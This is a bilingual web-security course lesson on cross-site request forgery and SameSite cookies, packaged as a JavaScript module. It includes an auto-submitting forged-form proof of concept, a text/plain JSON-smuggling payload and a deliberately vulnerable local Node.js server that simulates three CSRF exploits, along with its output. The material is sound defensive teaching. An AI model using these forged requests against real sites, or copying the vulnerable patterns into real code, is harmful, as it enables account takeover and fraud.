/**
 * web-security — Chapter 5 — CSRF, CORS and clickjacking / Chương 5 — CSRF, CORS và clickjacking
 * Soạn: Gemini 4 Neon (Antigravity) theo scratchpad agy-a-web-security/BRIEF.md · máy đo kiem.mjs (output đối chiếu lần chạy thật, URL GET 200)
 * · soát kiến thức Claude Sonnet 5.5. Ghép bằng ghep.mjs 2026-11-29T16:06. GIỮ slug + title chương (seeder neo bằng chúng).
 */
export default {
  title: "Chapter 5 — CSRF, CORS and clickjacking|||Chương 5 — CSRF, CORS và clickjacking",
  description: "Trình duyệt giúp gì và không giúp gì.",
  lessons: [
    {
      title: "5.1 — CSRF, and why SameSite changed the game|||5.1 — CSRF, và vì sao SameSite đổi cuộc chơi",
      slug: "sec-5-1-csrf",
      type: "LESSON",
      isFreePreview: true,
      description: "Hiểu tận gốc cơ chế tấn công CSRF (form giả tự gửi, GET đổi trạng thái, form text/plain giả JSON), thấy vì sao SameSite=Lax đổi cuộc chơi nhưng vẫn còn 5 điểm mù (GET, ngoại lệ 2 phút Lax+POST, subdomain cùng site, SameSite=None), rồi dựng phòng thủ đa lớp bằng Synchronizer Token, Signed Double-Submit Cookie (HMAC + __Host-), Fetch Metadata (Sec-Fetch-Site) + Origin trên Node.js/Express/Next.js và Spring Boot kèm 7 test hồi quy.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 5 · Lesson 5.1 · CSRF, CORS and clickjacking</span>
<h2>When your browser signs a stranger's form — CSRF, tokens, and why SameSite changed the game</h2>
<p class="lead">In <a href="/courses/web-security/learn?lessonSlug=sec-4-2-phien">Lesson 4.2</a>, you armored session cookies so attackers cannot read or steal them with JavaScript or Wi-Fi sniffing. Now face a stranger twist: what if an attacker never steals your cookie at all, yet tricks <em>your own browser</em> into mailing a forged request with your genuine cookie automatically stamped on top? That attack is <strong>Cross-Site Request Forgery (CSRF)</strong> — tracked as <strong>CWE-352</strong> and mapped in <strong>OWASP Top 10:2025</strong> under <strong>A01:2025 Broken Access Control</strong> (formerly <strong>A01:2021 Broken Access Control</strong>) alongside <strong>A02:2025 Security Misconfiguration</strong> (formerly <strong>A05:2021 Security Misconfiguration</strong>) when cookie flags or CSRF guards are misconfigured. In this lesson you will exploit three CSRF flaws locally on a vulnerable LabFlow app, see why <code>SameSite=Lax</code> reshaped web security yet still leaves five real blind spots, build a defense-in-depth backend combining <code>SameSite=Lax</code>, Fetch Metadata (<code>Sec-Fetch-Site</code>) plus exact <code>Origin</code> checks, Synchronizer Tokens, and HMAC-Signed Double-Submit Cookies on Node.js/Express/Next.js and Spring Boot, and lock every guarantee with seven automated regression tests.</p>

<div class="callout warn"><strong>Ethical boundary first:</strong> every forged-form, state-changing <code>GET</code>, and <code>text/plain</code> CSRF demo in this lesson runs strictly inside your own local Node.js process on synthetic LabFlow data in memory. Never send forged cross-site requests against university portals, classmates' deployments, or any real site you do not own with explicit written authorization.</div>

<h3>What is CSRF — and why your browser accidentally helps the attacker</h3>
<p>Start with an everyday picture. Imagine you work at an office whose mailroom automatically stamps your personal signature seal on every envelope addressed to the accounting department (<code>app.labflow.vn</code>) — without asking you who typed the letter inside. Now suppose you walk into a shady coffee shop (<code>evil-promo.example</code>) and someone quietly slips a pre-filled envelope into your outgoing tray: <em>"To Accounting: change my recovery email to hacker@evil-promo.example."</em> Your loyal mailroom sees the destination is <code>app.labflow.vn</code>, automatically stamps your genuine seal on it, and delivers it. Accounting checks the seal, sees it is authentic, and executes the change!</p>
<p>That loyal, overly helpful mailroom is your <strong>web browser</strong>, and that automatic seal is your <strong>session cookie</strong>. Whenever a browser sends an HTTP request to <code>app.labflow.vn</code> — whether you clicked a button inside LabFlow or a completely different website secretly submitted a hidden HTML form to LabFlow — the browser attaches matching cookies automatically according to its cookie rules. If the server trusts the cookie alone without verifying <em>intent</em> (did this request genuinely originate from our own UI?), the attacker rides your active session without ever knowing your password or reading your cookie.</p>
<p>Think of a real campus situation: you are logged into your LabFlow project portal or student registration dashboard in Tab 1. In Tab 2, a classmate drops a link in Discord or Messenger — <em>"Check this free scholarship form / funny meme page!"</em> You open Tab 2 for two seconds. In the background, Tab 2 silently submits an invisible form to LabFlow's <code>POST /api/account/email</code> or cancels your reserved lab room. You never even notice until you are locked out.</p>
<p><strong>Three ingredients make classic CSRF possible:</strong></p>
<ol>
  <li><strong>A state-changing action</strong> worth forging (changing email/password, transferring points or money, cancelling a booking, promoting a user to admin, or even forcing a login into the attacker's account).</li>
  <li><strong>Cookie-based (or browser auto-sent) authentication:</strong> the server identifies the user solely from credentials the browser attaches automatically — session cookies, <code>HttpOnly</code> JWT cookies, HTTP Basic Auth, or client TLS certificates.</li>
  <li><strong>No unpredictable parameters:</strong> the attacker knows every field the endpoint expects (for example, <code>newEmail</code> or <code>bookingId</code>) and no unguessable secret token is required.</li>
</ol>
<p><strong>What if a developer says "My endpoint uses <code>POST</code> and expects JSON, not <code>GET</code> — so I am safe"?</strong> Hold that thought! As you will see in Demo 1 in a moment, an attacker page can auto-submit a cross-site <code>POST</code> form in five lines of HTML, and if your backend parses JSON without strictly verifying <code>Content-Type: application/json</code>, even an HTML form with <code>enctype="text/plain"</code> can smuggle valid JSON past the browser without triggering a CORS preflight!</p>

<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">Victim logs into LabFlow</span><span class="lz-d"><code>an_sv</code> signs in at <code>https://app.labflow.vn</code> and receives a valid session cookie stored in the browser.</span></div>
  <div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">Victim visits attacker page</span><span class="lz-d">In another tab, <code>an_sv</code> opens <code>https://evil-promo.example</code> (a bait link, forum page, or compromised blog).</span></div>
  <div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">Forged form fires &amp; browser attaches cookie</span><span class="lz-d">The attacker page auto-submits a hidden request to <code>app.labflow.vn</code>; if cookie rules allow it, the browser stamps <code>Cookie: sid=...</code> automatically.</span></div>
  <div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">Server trusts cookie and mutates state</span><span class="lz-d">LabFlow sees a valid session cookie, skips origin and CSRF token checks, and silently updates <code>an_sv</code>'s email to the attacker's address.</span></div>
</div>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-5-1-csrf-a1.webp" alt="How CSRF works: a malicious webpage submits a hidden order toward the target server, the user's browser automatically stamps the genuine session cookie onto that request, and the server obeys because the cookie is valid."></p>
<p><em>Above:</em> the core mechanism of CSRF. Notice that the attacker never breaks into the server and never reads the victim's cookie. Instead, the attacker uses the victim's own browser as an unwitting courier that automatically attaches the golden session seal to a forged order.</p>

<p><strong>Do not confuse CSRF with XSS (<a href="/courses/web-security/learn?lessonSlug=sec-2-1-cac-loai">Lesson 2.1</a>):</strong> beginners mix these two up constantly in exams and interviews. Put them side by side:</p>
<table>
  <thead>
    <tr>
      <th>Dimension</th>
      <th>XSS (Cross-Site Scripting)</th>
      <th>CSRF (Cross-Site Request Forgery)</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td>Where attacker code runs</td>
      <td><strong>Inside your own origin</strong> (<code>app.labflow.vn</code>)</td>
      <td>On a <strong>different website</strong> (<code>evil-promo.example</code>) or sibling subdomain</td>
    </tr>
    <tr>
      <td>Direction of broken trust</td>
      <td>Browser trusts code coming from your site</td>
      <td>Your server trusts requests arriving from the victim's browser</td>
    </tr>
    <tr>
      <td>Can attacker read HTTP responses?</td>
      <td><strong>Yes</strong> — full DOM, <code>localStorage</code>, and <code>fetch()</code> response access</td>
      <td><strong>No</strong> (blocked by Same-Origin Policy, unless CORS is misconfigured — see <a href="/courses/web-security/learn?lessonSlug=sec-5-2-cors">Lesson 5.2</a>)</td>
    </tr>
    <tr>
      <td>Does <code>HttpOnly</code> stop it?</td>
      <td>Hides raw cookie string, does NOT stop in-page <code>fetch()</code></td>
      <td><strong>No</strong> — the browser itself attaches <code>HttpOnly</code> cookies automatically!</td>
    </tr>
    <tr>
      <td>Does a CSRF token stop it?</td>
      <td><strong>No</strong> — same-origin XSS simply reads the CSRF token from the DOM or API</td>
      <td><strong>Yes</strong> — cross-origin pages cannot read your site's secret CSRF token</td>
    </tr>
  </tbody>
</table>

<p>Here is what a classic forged auto-submitting HTML form hosted on <code>https://evil-promo.example</code> looks like (illustrative HTML snippet — not executed in Node; it mirrors Exploit 1 in Demo 1 below):</p>
<pre><code class="language-html"><span class="tok-comment">&lt;!-- Hosted on https://evil-promo.example/scholarship.html (illustrative PoC only) --&gt;</span>
&lt;form id="forged" action="https://app.labflow.vn/api/account/email" method="POST"&gt;
  &lt;input type="hidden" name="newEmail" value="hacker@evil-promo.example" /&gt;
&lt;/form&gt;
&lt;script&gt;
  <span class="tok-comment">// Fires automatically the instant the victim opens this page</span>
  document.getElementById('forged').submit();
&lt;/script&gt;</code></pre>
<p>Notice two scary details about that 6-line page: first, the victim never has to click any button on the attacker's page; second, HTML forms with <code>application/x-www-form-urlencoded</code>, <code>multipart/form-data</code>, or <code>text/plain</code> are classified by browsers as <strong>simple requests</strong>, so the browser fires them cross-site immediately <em>without</em> asking the target server via a CORS <code>OPTIONS</code> preflight!</p>

<h3>See it with your own eyes: three CSRF exploits on a vulnerable LabFlow backend</h3>
<p>Let us prove all three classic CSRF attacks locally in a single Node.js script with zero external packages. Run <code>chay/sec-5-1-csrf/01-csrf-loi-va-khai-thac.mjs</code> and watch a simulated browser cookie jar execute: (1) a hidden auto-submitting <code>POST</code> form against a legacy / <code>SameSite=None</code> cookie, (2) a top-level <code>GET</code> link cancelling booking #42 <em>even after</em> <code>SameSite=Lax</code> is turned on, and (3) an <code>enctype="text/plain"</code> form smuggling a valid JSON payload into a points-transfer API that forgets to verify <code>Content-Type</code>:</p>

<pre><code class="language-javascript"><span class="tok-comment">// Save as chay/sec-5-1-csrf/01-csrf-loi-va-khai-thac.mjs</span>
<span class="tok-comment">// Run locally: node chay/sec-5-1-csrf/01-csrf-loi-va-khai-thac.mjs</span>
<span class="tok-comment">// Deliberately vulnerable LabFlow app showing 3 real CSRF exploit paths in memory.</span>

const users = {
  an_sv: { email: 'an.sv@fpt.edu.vn', points: 100 },
  hacker_sv: { email: 'hacker@evil-promo.example', points: 0 },
};

const bookings = new Map([
  ['42', { id: '42', owner: 'an_sv', room: 'Lab B301', status: 'ACTIVE' }],
]);

const sessions = new Map([
  ['sid-an-9911', { user: 'an_sv', sameSite: 'None' }],
]);

function parseCookies(cookieHeader = '') {
  const out = {};
  for (const part of cookieHeader.split(';')) {
    const idx = part.indexOf('=');
    if (idx === -1) continue;
    out[part.slice(0, idx).trim()] = part.slice(idx + 1).trim();
  }
  return out;
}

<span class="tok-comment">// Simulated browser: attaches cookie automatically according to SameSite rules</span>
function simulateBrowserRequest({ fromSite, targetSite, method, path, contentType, body, isTopLevelNav, cookieJar }) {
  const sameSite = cookieJar.sameSite;
  const isCrossSite = fromSite !== targetSite;
  let attachCookie = true;

  if (isCrossSite) {
    if (sameSite === 'Strict') {
      attachCookie = false;
    } else if (sameSite === 'Lax') {
      <span class="tok-comment">// SameSite=Lax still attaches cookies on top-level safe (GET) navigations</span>
      attachCookie = Boolean(isTopLevelNav &amp;&amp; method === 'GET');
    }
  }

  const headers = {
    origin: fromSite,
    'content-type': contentType || '',
  };
  if (attachCookie &amp;&amp; cookieJar.sid) {
    headers.cookie = &#96;sid=&#36;{cookieJar.sid}&#96;;
  }

  return handleVulnerableServer({ method, path, headers, rawBody: body || '' });
}

<span class="tok-comment">// Vulnerable LabFlow backend: no CSRF token, no Origin/Sec-Fetch-Site check,</span>
<span class="tok-comment">// mutates state on GET, and calls JSON.parse() without checking Content-Type.</span>
function handleVulnerableServer({ method, path, headers, rawBody }) {
  const parsed = new URL(path, 'https://app.labflow.vn');
  const cookies = parseCookies(headers.cookie);
  const session = cookies.sid ? sessions.get(cookies.sid) : null;

  if (!session) {
    return { status: 401, body: { error: 'Chua dang nhap (khong co cookie)' } };
  }

  <span class="tok-comment">// BUG 1: Changes email via POST form, trusts Cookie alone, no CSRF token</span>
  if (method === 'POST' &amp;&amp; parsed.pathname === '/api/account/email') {
    const params = new URLSearchParams(rawBody);
    const newEmail = params.get('newEmail');
    users[session.user].email = newEmail;
    return { status: 200, body: { ok: true, user: session.user, newEmail } };
  }

  <span class="tok-comment">// BUG 2: Cancels booking on GET! Even SameSite=Lax sends cookie on top-level link clicks</span>
  if (method === 'GET' &amp;&amp; parsed.pathname === '/api/bookings/cancel') {
    const id = parsed.searchParams.get('id');
    const booking = bookings.get(id);
    if (!booking || booking.owner !== session.user) {
      return { status: 404, body: { error: 'Khong tim thay lich' } };
    }
    booking.status = 'CANCELLED';
    return { status: 200, body: { ok: true, bookingId: id, status: booking.status } };
  }

  <span class="tok-comment">// BUG 3: Points-transfer API parses JSON without checking Content-Type === application/json</span>
  if (method === 'POST' &amp;&amp; parsed.pathname === '/api/transfer-points') {
    const data = JSON.parse(rawBody);
    const amount = Number(data.points);
    users[session.user].points -= amount;
    users[data.to].points += amount;
    return {
      status: 200,
      body: { ok: true, from: session.user, to: data.to, transferred: amount },
    };
  }

  return { status: 404, body: { error: 'Not found' } };
}

console.log('=== TRANG THAI BAN DAU CUA an_sv ===');
console.log('Email:', users.an_sv.email, '| Diem:', users.an_sv.points, '| Lich #42:', bookings.get('42').status);

console.log('&#92;n=== KHAI THAC 1: FORM HTML GIA TU SUBMIT (SameSite=None / truoc thoi SameSite) ===');
const jarLegacy = { sid: 'sid-an-9911', sameSite: 'None' };
const res1 = simulateBrowserRequest({
  fromSite: 'https://evil-promo.example',
  targetSite: 'https://app.labflow.vn',
  method: 'POST',
  path: '/api/account/email',
  contentType: 'application/x-www-form-urlencoded',
  body: 'newEmail=hacker@evil-promo.example',
  isTopLevelNav: true,
  cookieJar: jarLegacy,
});
console.log('Trang doc gui POST form an =&gt; HTTP', res1.status, JSON.stringify(res1.body));
console.log('Email an_sv sau don 1:', users.an_sv.email);

console.log('&#92;n=== KHAI THAC 2: BAT SameSite=Lax NHUNG ENDPOINT HUY LICH DUNG GET ===');
const jarLax = { sid: 'sid-an-9911', sameSite: 'Lax' };
const res2 = simulateBrowserRequest({
  fromSite: 'https://evil-promo.example',
  targetSite: 'https://app.labflow.vn',
  method: 'GET',
  path: '/api/bookings/cancel?id=42',
  isTopLevelNav: true,
  cookieJar: jarLax,
});
console.log('Nan nhan bam link doc (top-level GET + SameSite=Lax) =&gt; HTTP', res2.status, JSON.stringify(res2.body));
console.log('Lich #42 sau don 2:', bookings.get('42').status);

console.log('&#92;n=== KHAI THAC 3: LUA API JSON BANG FORM enctype="text/plain" (KHONG CAN PREFLIGHT) ===');
<span class="tok-comment">// HTML form &lt;input name='{"to":"hacker_sv","points":50,"pad":"' value='"}'&gt; sends valid JSON as text/plain</span>
const forgedTextPlainJson = '{"to":"hacker_sv","points":50,"pad":"="}';
const res3 = simulateBrowserRequest({
  fromSite: 'https://evil-promo.example',
  targetSite: 'https://app.labflow.vn',
  method: 'POST',
  path: '/api/transfer-points',
  contentType: 'text/plain',
  body: forgedTextPlainJson,
  isTopLevelNav: true,
  cookieJar: jarLegacy,
});
console.log('Form text/plain gui payload:', forgedTextPlainJson);
console.log('Server parse JSON khong kiem Content-Type =&gt; HTTP', res3.status, JSON.stringify(res3.body));
console.log('Diem an_sv:', users.an_sv.points, '| Diem hacker_sv:', users.hacker_sv.points);</code></pre>

<div class="out">=== TRANG THAI BAN DAU CUA an_sv ===
Email: an.sv@fpt.edu.vn | Diem: 100 | Lich #42: ACTIVE

=== KHAI THAC 1: FORM HTML GIA TU SUBMIT (SameSite=None / truoc thoi SameSite) ===
Trang doc gui POST form an =&gt; HTTP 200 {"ok":true,"user":"an_sv","newEmail":"hacker@evil-promo.example"}
Email an_sv sau don 1: hacker@evil-promo.example

=== KHAI THAC 2: BAT SameSite=Lax NHUNG ENDPOINT HUY LICH DUNG GET ===
Nan nhan bam link doc (top-level GET + SameSite=Lax) =&gt; HTTP 200 {"ok":true,"bookingId":"42","status":"CANCELLED"}
Lich #42 sau don 2: CANCELLED

=== KHAI THAC 3: LUA API JSON BANG FORM enctype="text/plain" (KHONG CAN PREFLIGHT) ===
Form text/plain gui payload: {"to":"hacker_sv","points":50,"pad":"="}
Server parse JSON khong kiem Content-Type =&gt; HTTP 200 {"ok":true,"from":"an_sv","to":"hacker_sv","transferred":50}
Diem an_sv: 50 | Diem hacker_sv: 50</div>

<p><em>Quick JS syntax note:</em> <code>new URL(path, 'https://app.labflow.vn')</code> safely splits a relative path like <code>/api/bookings/cancel?id=42</code> into <code>parsed.pathname</code> and <code>parsed.searchParams.get('id')</code>, while <code>new URLSearchParams(rawBody)</code> decodes classic <code>key=value&amp;...</code> HTML form bodies with built-in Node APIs — zero extra packages needed.</p>
<p>Look closely at <strong>Exploit 3</strong> in that output — it catches even experienced backend developers off guard! When a browser submits an HTML form with <code>enctype="text/plain"</code>, it serializes each field as <code>name=value</code> with NO URL-encoding. So if the attacker puts <code>name='{"to":"hacker_sv","points":50,"pad":"'</code> and <code>value='"}'</code>, the browser literally writes <code>{"to":"hacker_sv","points":50,"pad":"="}</code> as the body with header <code>Content-Type: text/plain</code>. That is 100% syntactically valid JSON! If your server runs <code>JSON.parse(rawBody)</code> or configures <code>express.json({ type: '*/*' })</code> without rejecting non-<code>application/json</code> content types, the attacker just bypassed the CORS preflight and forged a JSON API call from a plain HTML form!</p>

<div class="pitfall co-tieu-de"><p><strong>Trap — "My backend uses <code>POST</code> and JSON, so plain HTML forms cannot perform CSRF against it!"</strong> False for two reasons. First, standard HTML forms send cross-site <code>POST</code> requests with <code>application/x-www-form-urlencoded</code>, <code>multipart/form-data</code>, or <code>text/plain</code> with <strong>zero CORS preflight</strong>. Second, if your parser accepts <code>text/plain</code> (or wildcard <code>*/*</code>) and hands the body to <code>JSON.parse()</code>, a crafted <code>enctype="text/plain"</code> form produces valid JSON! Always enforce strict <code>Content-Type: application/json</code> (returning <code>415 Unsupported Media Type</code> otherwise) <em>and</em> pair it with real CSRF defenses.</p></div>

<h3>Why SameSite=Lax changed the game — and the five blind spots it still leaves open</h3>
<p>For over a decade, CSRF was everywhere on the web because browsers had one dangerous default: <strong>cookies without a <code>SameSite</code> attribute were attached to every cross-site request</strong> (equivalent to <code>SameSite=None</code> today). Any logged-in web app that forgot CSRF tokens on even a single route could be silently driven by any malicious tab.</p>
<p>Starting in 2020 — led by Chrome 80 and followed by Edge and other Chromium-based browsers aligned with the RFC 6265bis drafts — Chromium changed its default for cookies without a <code>SameSite</code> attribute to <strong><code>SameSite=Lax</code></strong>. Crucially, <strong>Firefox and Safari do NOT default to <code>SameSite=Lax</code></strong> when the attribute is omitted, so you must <strong>always write <code>SameSite=Lax</code> explicitly</strong> in <code>Set-Cookie</code> (once declared explicitly, every modern browser enforces it consistently). Here is how explicit <code>SameSite=Lax</code> changes the rules:</p>
<ul>
  <li><strong>Cross-site subrequests and <code>POST</code> forms drop the cookie:</strong> a hidden auto-submitting <code>&lt;form method="POST"&gt;</code>, a background <code>fetch()</code>, or a cross-site <code>&lt;img&gt;</code> tag coming from <code>evil-promo.example</code> no longer carries a <code>SameSite=Lax</code> session cookie. Whenever cookies declare <code>SameSite=Lax</code> explicitly (and on Chromium browsers after the 2-minute window), the easiest class of drive-by cross-site <code>POST</code> form CSRF is stopped right in the browser!</li>
  <li><strong>Top-level safe navigations keep working:</strong> when you click a normal link to <code>https://app.labflow.vn/rooms/B301</code> from Gmail, Messenger, or Google Search, the browser performs a top-level <code>GET</code> navigation and <em>does</em> send the <code>SameSite=Lax</code> cookie so you stay logged in smoothly (unlike <code>SameSite=Strict</code>, which drops the cookie and makes users look logged out on every external link click).</li>
</ul>

<p><strong>So why is <code>SameSite=Lax</code> NOT the end of the story?</strong> Run Demo 2 (<code>chay/sec-5-1-csrf/02-samesite-va-diem-mu.mjs</code>) to inspect the browser decision matrix across six real scenarios — pay special attention to Scenarios 4, 5, and 6:</p>

<pre><code class="language-javascript"><span class="tok-comment">// Save as chay/sec-5-1-csrf/02-samesite-va-diem-mu.mjs</span>
<span class="tok-comment">// Run locally: node chay/sec-5-1-csrf/02-samesite-va-diem-mu.mjs</span>
<span class="tok-comment">// Models browser cookie decisions across SameSite modes and Sec-Fetch-Site in 6 scenarios.</span>

function getSite(origin) {
  const u = new URL(origin);
  const parts = u.hostname.split('.');
  <span class="tok-comment">// Simplified eTLD+1 extraction for our demo domains (.vn, .example)</span>
  const registrable = parts.slice(-2).join('.');
  return &#96;&#36;{u.protocol}//&#36;{registrable}&#96;;
}

function browserDecision({ mode, fromOrigin, targetOrigin, method, isTopLevelNav, cookieAgeSec = 300 }) {
  const sameOrigin = fromOrigin === targetOrigin;
  const sameSite = getSite(fromOrigin) === getSite(targetOrigin);

  <span class="tok-comment">// Sec-Fetch-Site is set automatically by the browser (unforgeable by attacker JS)</span>
  const secFetchSite = sameOrigin ? 'same-origin' : sameSite ? 'same-site' : 'cross-site';

  let sendCookie = false;
  if (sameSite) {
    sendCookie = true;
  } else if (mode === 'None') {
    sendCookie = true;
  } else if (mode === 'Strict') {
    sendCookie = false;
  } else if (mode === 'Lax-explicit') {
    sendCookie = Boolean(isTopLevelNav &amp;&amp; method === 'GET');
  } else if (mode === 'Omitted-Chrome') {
    <span class="tok-comment">// Chrome's 2-minute Lax+POST grace window when SameSite is omitted</span>
    const inGraceWindow = isTopLevelNav &amp;&amp; method === 'POST' &amp;&amp; cookieAgeSec &lt;= 120;
    sendCookie = Boolean((isTopLevelNav &amp;&amp; method === 'GET') || inGraceWindow);
  }

  return { sendCookie: sendCookie ? 'GUI' : 'CHAN', secFetchSite };
}

const scenarios = [
  {
    name: '1. Form POST binh thuong trong app',
    fromOrigin: 'https://app.labflow.vn',
    targetOrigin: 'https://app.labflow.vn',
    method: 'POST',
    isTopLevelNav: false,
    cookieAgeSec: 300,
  },
  {
    name: '2. Bam link tu email vao trang xem phong (GET)',
    fromOrigin: 'https://mail.example',
    targetOrigin: 'https://app.labflow.vn',
    method: 'GET',
    isTopLevelNav: true,
    cookieAgeSec: 300,
  },
  {
    name: '3. Form POST gia tu trang doc (sau 5 phut)',
    fromOrigin: 'https://evil-promo.example',
    targetOrigin: 'https://app.labflow.vn',
    method: 'POST',
    isTopLevelNav: true,
    cookieAgeSec: 300,
  },
  {
    name: '4. Form POST gia trong 90 giay dau sau login',
    fromOrigin: 'https://evil-promo.example',
    targetOrigin: 'https://app.labflow.vn',
    method: 'POST',
    isTopLevelNav: true,
    cookieAgeSec: 90,
  },
  {
    name: '5. Link doc goi GET /api/bookings/cancel?id=42',
    fromOrigin: 'https://evil-promo.example',
    targetOrigin: 'https://app.labflow.vn',
    method: 'GET',
    isTopLevelNav: true,
    cookieAgeSec: 300,
  },
  {
    name: '6. Subdomain bi XSS (promo.labflow.vn -&gt; app.labflow.vn)',
    fromOrigin: 'https://promo.labflow.vn',
    targetOrigin: 'https://app.labflow.vn',
    method: 'POST',
    isTopLevelNav: true,
    cookieAgeSec: 300,
  },
];

console.log('=== MA TRAN SAMESITE &amp; SEC-FETCH-SITE QUA 6 TINH HUONG ===');
for (const s of scenarios) {
  const none = browserDecision({ mode: 'None', ...s });
  const omitted = browserDecision({ mode: 'Omitted-Chrome', ...s });
  const lax = browserDecision({ mode: 'Lax-explicit', ...s });
  const strict = browserDecision({ mode: 'Strict', ...s });
  console.log(&#96;&#92;n&#36;{s.name}&#96;);
  console.log(&#96;  Tu: &#36;{s.fromOrigin} -&gt; &#36;{s.targetOrigin} [&#36;{s.method}]&#96;);
  console.log(&#96;  Sec-Fetch-Site: &#36;{lax.secFetchSite}&#96;);
  console.log(&#96;  None: &#36;{none.sendCookie} | Bo trong (Chrome): &#36;{omitted.sendCookie} | Lax (ro rang): &#36;{lax.sendCookie} | Strict: &#36;{strict.sendCookie}&#96;);
}</code></pre>

<div class="out">=== MA TRAN SAMESITE &amp; SEC-FETCH-SITE QUA 6 TINH HUONG ===

1. Form POST binh thuong trong app
  Tu: https://app.labflow.vn -&gt; https://app.labflow.vn [POST]
  Sec-Fetch-Site: same-origin
  None: GUI | Bo trong (Chrome): GUI | Lax (ro rang): GUI | Strict: GUI

2. Bam link tu email vao trang xem phong (GET)
  Tu: https://mail.example -&gt; https://app.labflow.vn [GET]
  Sec-Fetch-Site: cross-site
  None: GUI | Bo trong (Chrome): GUI | Lax (ro rang): GUI | Strict: CHAN

3. Form POST gia tu trang doc (sau 5 phut)
  Tu: https://evil-promo.example -&gt; https://app.labflow.vn [POST]
  Sec-Fetch-Site: cross-site
  None: GUI | Bo trong (Chrome): CHAN | Lax (ro rang): CHAN | Strict: CHAN

4. Form POST gia trong 90 giay dau sau login
  Tu: https://evil-promo.example -&gt; https://app.labflow.vn [POST]
  Sec-Fetch-Site: cross-site
  None: GUI | Bo trong (Chrome): GUI | Lax (ro rang): CHAN | Strict: CHAN

5. Link doc goi GET /api/bookings/cancel?id=42
  Tu: https://evil-promo.example -&gt; https://app.labflow.vn [GET]
  Sec-Fetch-Site: cross-site
  None: GUI | Bo trong (Chrome): GUI | Lax (ro rang): GUI | Strict: CHAN

6. Subdomain bi XSS (promo.labflow.vn -&gt; app.labflow.vn)
  Tu: https://promo.labflow.vn -&gt; https://app.labflow.vn [POST]
  Sec-Fetch-Site: same-site
  None: GUI | Bo trong (Chrome): GUI | Lax (ro rang): GUI | Strict: GUI</div>

<p>Read Scenarios 4, 5, and 6 again — they expose the <strong>five real blind spots of relying on <code>SameSite</code> alone</strong>:</p>
<ol>
  <li><strong>Blind spot #1 — State-changing <code>GET</code> (and <code>_method</code> override):</strong> Scenario 5 proves that clicking a top-level link to <code>GET /api/bookings/cancel?id=42</code> still carries a <code>SameSite=Lax</code> cookie! Worse, some legacy frameworks enable method override middleware (e.g., <code>GET /bookings/42?_method=DELETE</code>), allowing a top-level <code>GET</code> to trigger a destructive <code>DELETE</code>. Never mutate state on <code>GET</code>, <code>HEAD</code>, or <code>OPTIONS</code>.</li>
  <li><strong>Blind spot #2 — Compromised sibling subdomains (<code>Same-Site ≠ Same-Origin</code>):</strong> Recall from <a href="/courses/web-security/learn?lessonSlug=sec-4-2-phien">Lesson 4.2</a> that a <em>Site</em> is <code>scheme + eTLD+1</code> (<code>https://labflow.vn</code>). Therefore, an old marketing blog at <code>https://promo.labflow.vn</code> and your main app at <code>https://app.labflow.vn</code> are <strong>same-site</strong>! Look at Scenario 6: a forged <code>POST</code> from <code>promo.labflow.vn</code> to <code>app.labflow.vn</code> passes <strong>both <code>SameSite=Lax</code> AND <code>SameSite=Strict</code></strong>! Yet notice the header <code>Sec-Fetch-Site: same-site</code> (NOT <code>same-origin</code>!) — the browser tells your server right away that the request came from a sibling subdomain!</li>
  <li><strong>Blind spot #3 — Chrome's 2-minute <code>Lax+POST</code> exception when <code>SameSite</code> is omitted:</strong> Look at Scenario 4! If a developer forgets to write <code>SameSite=Lax</code> explicitly in <code>Set-Cookie</code> and relies on Chrome's default, Chrome still attaches that fresh cookie to top-level cross-site <code>POST</code> forms during its first 120 seconds (a compatibility grace window for legacy SSO redirects). Writing <code>SameSite=Lax</code> explicitly eliminates that 2-minute hole immediately.</li>
  <li><strong>Blind spot #4 — Flows that must use <code>SameSite=None; Secure</code>:</strong> Cross-site embedded widgets, third-party iframes, or cross-site payment/OAuth <code>POST</code> callbacks using <code>SameSite=None; Secure</code> receive zero SameSite protection.</li>
  <li><strong>Blind spot #5 — Browser default differences, older WebViews, and open redirects:</strong> If you omit <code>SameSite</code>, <strong>Firefox and Safari do not default to <code>SameSite=Lax</code></strong> (only Chrome, Edge, and other Chromium browsers do), leaving Firefox and Safari users wide open to cross-site <code>POST</code> forms. Older browsers or embedded mobile WebViews may also enforce <code>SameSite</code> inconsistently, and an open redirect on your own origin can chain with top-level navigations. Always set <code>SameSite=Lax</code> explicitly and pair it with server-side checks.</li>
</ol>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-5-1-csrf-a2.webp" alt="Comparison between relying on SameSite=Lax alone, where sibling-subdomain requests and state-changing top-level GET links still slip through, versus defense in depth combining SameSite=Lax, Fetch Metadata plus Origin checks, and per-session CSRF tokens."></p>
<p><em>Above:</em> <code>SameSite=Lax</code> is a huge outer barrier that stops casual cross-site <code>POST</code> forms, yet sibling-subdomain requests and top-level <code>GET</code> mutations still slip around it. True defense in depth stacks three coordinated gates so no single gap compromises the server.</p>

<div class="pitfall co-tieu-de"><p><strong>Trap — "<code>SameSite=Lax</code> (or <code>SameSite=Strict</code>) solved CSRF forever, so we can remove CSRF tokens!"</strong> No. <code>SameSite=Lax</code> is a fantastic <em>first layer</em>, not a sole defense. A forgotten subdomain with XSS (<code>promo.labflow.vn</code> → <code>app.labflow.vn</code>) bypasses both <code>SameSite=Lax</code> and <code>SameSite=Strict</code> completely, while any accidental state-changing <code>GET</code> bypasses <code>SameSite=Lax</code>. Always combine explicit <code>SameSite=Lax</code> with server-side origin/Fetch Metadata verification and CSRF tokens.</p></div>

<h3>Defense in depth: Synchronizer Token, Signed Double-Submit Cookie, and Fetch Metadata</h3>
<p>Now let us build the complete four-layer CSRF shield recommended by the OWASP CSRF Prevention Cheat Sheet. Each layer is simple, fast, and covers the others' blind spots:</p>

<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">Layer 1 · Cookie &amp; HTTP semantics</span><span class="lz-v">Explicit <code>__Host-sid=...; Path=/; HttpOnly; Secure; SameSite=Lax</code> (never omit <code>SameSite</code>), never mutate state on <code>GET</code>/<code>HEAD</code>/<code>OPTIONS</code>, and enforce strict <code>Content-Type: application/json</code> on JSON APIs.</span></div>
